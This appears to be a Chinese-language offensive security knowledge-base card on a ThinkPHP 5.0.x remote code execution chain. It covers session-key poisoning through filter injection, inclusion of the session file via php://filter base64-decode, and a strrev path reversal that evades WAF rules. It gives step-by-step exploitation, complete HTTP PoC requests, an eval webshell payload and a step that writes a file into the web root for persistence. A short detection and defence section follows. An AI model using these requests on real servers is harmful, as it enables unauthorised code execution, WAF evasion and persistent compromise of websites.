---
id: web-php-framework-thinkphp-5x-session-key-include-base64-strrev-rce
title: ThinkPHP 5.0.x 过滤器注入会话键投毒 + __include_file 包含 sess 文件：php://filter base64-decode 洗序列化外壳、filter[]=strrev 反序绕 WAF
type: scenario
domain: web
path: web/php/framework
technique: thinkphp-filter-session-key-poisoning-include-base64-strrev-rce
tags:
- php
- thinkphp
- session
- file-inclusion
- rce
- base64
- php-filter
- strrev
- waf-bypass
- filter-injection
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V866
  verified_at: '2026-11-16T16:25:26+08:00'
  notes: 已对照原文(9982)与11张截图核对会话键投毒(图07)、直接包含(图08-09语法错误)、php://filter被拦(图10)、strrev反序成功phpinfo(图11)；已修正反序串为截图实际值(7111_sses/...edoced-46esab.trevnoc/=daer/...，还原为/tmp/sess_1117)并澄清aa对齐前缀。未验证点：对齐补齐位数依赖真实会话文件内容，无法本地复现。
url: /docs/web/php/framework/web-php-framework-thinkphp-5x-session-key-include-base64-strrev-rce/
draft: false
kb_aliases:
- ThinkPHP Session 文件包含
- think\Session::set 会话键投毒
- think\__include_file
- sess_ 文件包含
- php://filter convert.base64-decode 会话
- strrev 反序绕 WAF
- TP5 过滤器注入 RCE
---

## 一句话结论

在 ThinkPHP 5.0.x 的 `_method=__construct` 过滤器注入点用 `think\Session::set` 作过滤器，可把任意请求参数值写成会话数组的键（值原样进入 `sess_<PHPSESSID>` 文件）；再用 `filter=think\__include_file` 包含该会话文件，配合 `php://filter/read=convert.base64-decode` 丢弃序列化外壳的非 base64 字节、只解码注入的 base64 载荷，即可让会话中的 `<?php ... ?>` 被 include 执行；当 WAF 拦截请求里的 `php://filter`、`sess_` 等明文关键词时，把路径整串反序发送并在过滤器链首加 `filter[]=strrev`，服务端会先反转还原再包含，从而在 `system` 等函数被禁用、直接写 shell 被拦截的环境下完成 RCE。

## 原理

- **会话键投毒**：过滤器注入把 `think\Session::set` 设为回调后，框架对每个请求参数值调用 `Session::set($value)`，单参数写法使该值成为会话数组的键、值置空。文件型 session 的存储格式是 `键名|序列化数据`，键名不做转义直接落盘，因此参数值里可以藏任意字节（案例会话文件可见 `think|a:6:{s:4:"eeee";s:0:"";s:11:"__construct";...}`，请求参数值全部变成了键）。
- **为什么载荷先 base64 化**：直接以 `<?php ...` 作参数值会被 WAF 拦截；即使写进会话，序列化结构紧跟在 `<?PHP` 之后（`s:5:"<?PHP";s:0:"";...}`），include 时后续的 `";s:0:"` 会被当成 PHP 代码解析而报 `syntax error, unexpected '";s:0:"'`。把载荷整体 base64 编码后只含 `[A-Za-z0-9+/=]`，既能通过 WAF，也不会与序列化语法冲突。
- **为什么包含时用 base64-decode 过滤器**：会话文件整体是 `think|a:N:{s:4:"...";...s:N:"aaPD9...";s:0:"";}` 这样的序列化文本，不是 PHP 代码。`convert.base64-decode` 会静默丢弃所有不在 base64 字母表中的字符（`| : { } " ; \` 等），把序列化结构里的字母数字和注入的 base64 串连起来统一解码：序列化字符解码成无害乱码（案例响应顶部可见乱码字节），注入的 base64 在正确分组对齐后还原为 `<?php ... ?>`，include 到该处即执行。
- **对齐补齐**：注入值前加两位 `aa` 是为了调整解码对齐——序列化外壳被剥离后剩下的有效 base64 字符数随会话里已有键的数量和长度变化，必须让注入载荷落在 4 字符分组边界上；换环境需按实际会话文件内容重新计算补齐位数。案例注入串为 `aaPD9waHAgZXZhbChiYXNlNjRfZGVjb2RlKCRfUE9TVFsnYWJjJ10pKTs/Pg`，`aa` 是对齐补齐，去掉前缀后的载荷 base64（`PD9...`）解码为 `<?php eval(base64_decode($_POST['abc']));?>`；整串直接 base64_decode 会因 `aa` 破坏分组而得到乱码，只有放进完整会话文本经 convert.base64-decode 清洗后才会对齐还原。
- **include 的执行者**：ThinkPHP 助手函数 `think\__include_file($file)` 的实现就是 `include $file`。把它设成过滤器后，框架对参数值调用 `call_user_func('think\__include_file', $value)`，等于执行 `include $value`；`$value` 是 `php://filter/read=convert.base64-decode/resource=/tmp/sess_<id>`，会话文件经过滤器转换后作为 PHP 执行。
- **strrev 反序绕 WAF**：WAF 会拦截请求中明文出现的 `php://filter`、`convert.base64-decode`、`sess_`、`/tmp` 等关键词。把整条伪协议路径反序（如原文 `7111_sses/pmt/=ecruoser/edoced-46esab.trevnoc/=daer/retlif//:php`，反序还原为 `php://filter/read=convert.base64-decode/resource=/tmp/sess_1117`），并在过滤器数组最前面加 `strrev`，框架按顺序先对参数值执行 `strrev` 还原出真实路径，再交给 `think\__include_file` 包含；WAF 看到的只是反序串，不命中关键词规则。
- **位置关系**：过滤器链 `filter[]=strrev&filter[]=think\__include_file` 中，`getFilter` 会在过滤器数组里插入一个默认值（null），`filterValue` 先移除该默认值，其余元素按声明顺序依次 `call_user_func`；因此 strrev 先执行还原路径、`think\__include_file` 随后包含，两步依次生效（案例最终请求回显 phpinfo 证明）。

## 触发条件

- ThinkPHP 5.0.x（案例实测 5.0.5 + PHP 5.6.40），存在 `_method=__construct` 过滤器注入点，未授权可达任意入口。
- PHP 会话使用文件存储（默认 files），`session.save_path` 可预测（案例为 `/tmp`，也可由报错泄露的站点路径推断）。
- 攻击者可固定 `PHPSESSID` Cookie，使后续包含请求命中同一会话文件。
- WAF 未拦截 `_method=__construct`、`think\Session::set`、`think\__include_file`、`strrev` 等关键词；会拦截 `php://filter`/`sess_` 明文时使用反序变体。
- `open_basedir` 未限制会话目录，会话文件可被 include；`allow_url_include` 关闭不影响本链（php://filter 是本机流包装器）。

## 利用步骤

1. 信息收集：向不存在的路径发请求触发 debug 报错，获取 ThinkPHP 版本、站点根路径与日志/会话目录线索；确认会话文件落在 `/tmp/sess_<PHPSESSID>` 一类可预测路径。
2. 确认过滤器注入可执行任意函数（如 `_method=__construct&method=get&filter=call_user_func&get[]=phpinfo` 返回 phpinfo）。
3. 固定 `PHPSESSID=1111`，先把 base64 载荷以会话键形式写入会话文件：
   `POST /` body：`_method=__construct&filter[]=think\Session::set&method=get&get[]=aaPD9waHAgZXZhbChiYXNlNjRfZGVjb2RlKCRfUE9TVFsnYWJjJ10pKTs/Pg&server[]=1`
   其中 `aa` 为对齐补齐，去掉 `aa` 后的 base64 解码为 `<?php eval(base64_decode($_POST['abc']));?>`。
4. 验证包含：`_method=__construct&method=get&filter=think\__include_file&get[]=/tmp/sess_1111`，响应原样输出序列化文本即说明包含生效。
5. 带过滤器包含执行：`_method=__construct&method=get&filter=think\__include_file&get[]=php://filter/read=convert.base64-decode/resource=/tmp/sess_1111`，会话中的 base64 被解码，`<?php eval(...) ?>` 执行；若该请求被 WAF 拦截（案例宝塔拦截），进入第 6 步。
6. 反序绕过：把路径整串反转并前置 `strrev` 过滤器（原文最终请求使用会话 `sess_1117`）——
   `_method=__construct&method=get&filter[]=strrev&filter[]=think\__include_file&get[]=7111_sses/pmt/=ecruoser/edoced-46esab.trevnoc/=daer/retlif//:php&abc=<base64(PHP 代码)>`
   `get[]` 反序还原为 `php://filter/read=convert.base64-decode/resource=/tmp/sess_1117`；请求携带 `abc` 参数，会话里的 `eval(base64_decode($_POST['abc']))` 解码执行，案例回显 phpinfo。
7. 持久化：把写马代码作为 `abc` 的 base64 值执行，例如 `file_put_contents('/www/wwwroot/test123.php',base64_decode("PD9waHAgcGhwaW5mbygpOz8+"));`，在 Web 目录落地 `<?php phpinfo();?>` 免杀壳。

## PoC

```text
# 1) 写会话（PHPSESSID=1111；get[] 值 = aa + base64(< ?php eval(base64_decode($_POST['abc']));? >)）
POST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded

_method=__construct&filter[]=think\Session::set&method=get&get[]=aaPD9waHAgZXZhbChiYXNlNjRfZGVjb2RlKCRfUE9TVFsnYWJjJ10pKTs/Pg&server[]=1

# 2) 直接包含验证（输出序列化文本）
POST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded

_method=__construct&method=get&filter=think\__include_file&get[]=/tmp/sess_1111

# 3) base64-decode 包含执行（可能被 WAF 拦截）
POST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded

_method=__construct&method=get&filter=think\__include_file&get[]=php://filter/read=convert.base64-decode/resource=/tmp/sess_1111

# 4) 路径反序 + strrev 绕过 WAF（原文 get[] 为 php://filter/read=convert.base64-decode/resource=/tmp/sess_1117 的反序）
POST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded

_method=__construct&method=get&filter[]=strrev&filter[]=think\__include_file&get[]=7111_sses/pmt/=ecruoser/edoced-46esab.trevnoc/=daer/retlif//:php&abc=<base64(PHP 代码)>
```

```php
// 会话中被解码执行的最小载荷（原文 get[] 去掉对齐前缀 aa 后的 base64 解码结果）
<?php eval(base64_decode($_POST['abc']));?>
```

## 变体与关联

- 关联：[[web-php-framework-thinkphp-5x-method-filter-chain-session-include]] 同样用 `think\Session::set` + `think\__include_file` 做会话包含，但走 `_method=filter` 链、用 `base64_decode` 先解码再按值写入会话、并用 `\think\Cookie::get` 把固定首参替换成会话路径；本卡是 `_method=__construct` 直控属性、把载荷以 base64 形式存为会话键、包含时再用 php://filter 解码，且增加了 strrev 反序绕 WAF，两者链细节与版本/PoC 不同。
- 关联：[[web-php-framework-thinkphp-5x-call-user-func-filter-post-rce]] 是本卡的入口原语（同一次测试先在 POST 体用 `filter=call_user_func&get[]=phpinfo` 验证注入和绕 WAF）。
- 关联：[[web-php-file-inclusion-session-poisoning-sess-file]] 是应用层写 `$_SESSION` + 应用层 include 的通用 session 包含；本卡没有应用写入点，而是利用 ThinkPHP 过滤器机制把参数值写成会话键，属于框架级变体。
- 变体：`filter[]=strrev` 反序思路可推广到同一注入点的其它危险参数——把命令或路径反序后放在 `server[REQUEST_METHOD]`/`get[]`，链首加 strrev 还原，可绕只看明文的 WAF 关键词规则。
- 变体：会话键也可直接存 PHP 代码，但需处理序列化尾部的 `";s:0:"";` 语法冲突（让载荷以 `?>` 结尾或改用 base64 解码壳）。
- 变体：日志包含同理——`think\__include_file` 可包含 `runtime/log/YYYYMM/DD.log`，把 PHP 代码写进访问日志后包含；案例中向日志写 `phpinfo()` 的请求被 WAF 拦截，未打通，仅验证了日志可包含。
- 边界：会话路径不可预测、`open_basedir` 限制 /tmp、`session.save_handler` 非 files、WAF 拦截 `_method=__construct`/`Session::set`/`__include_file` 或 `strrev` 关键字、过滤器机制被补丁收紧时链失效。

## 检测与防御

- 检测：POST 体出现 `_method=__construct`、`filter[]=think\Session::set`、`think\__include_file`、`strrev` 组合；`get[]` 值为长 base64 串或明显反序的伪协议路径（`php` 结尾、`sses`、`ecruoser` 等特征）；同一 PHPSESSID 先写会话再请求包含 `sess_` 文件；`php://filter` base64-decode 读取 /tmp 会话文件；响应顶部出现乱码后紧跟正常页面。
- 防御：升级 ThinkPHP 修复版本；禁止 `_method` 动态调用任意方法、禁止 `filter` 属性注入；会话文件目录移出 /tmp 并加 open_basedir 限制，防止被 include；WAF 对反序/编码变形做归一化检测，检查 POST 体而不只是 URL；对 `think\Session::set`、`__include_file` 等框架危险回调加禁用名单；开启 debug 的生产环境必须关闭。
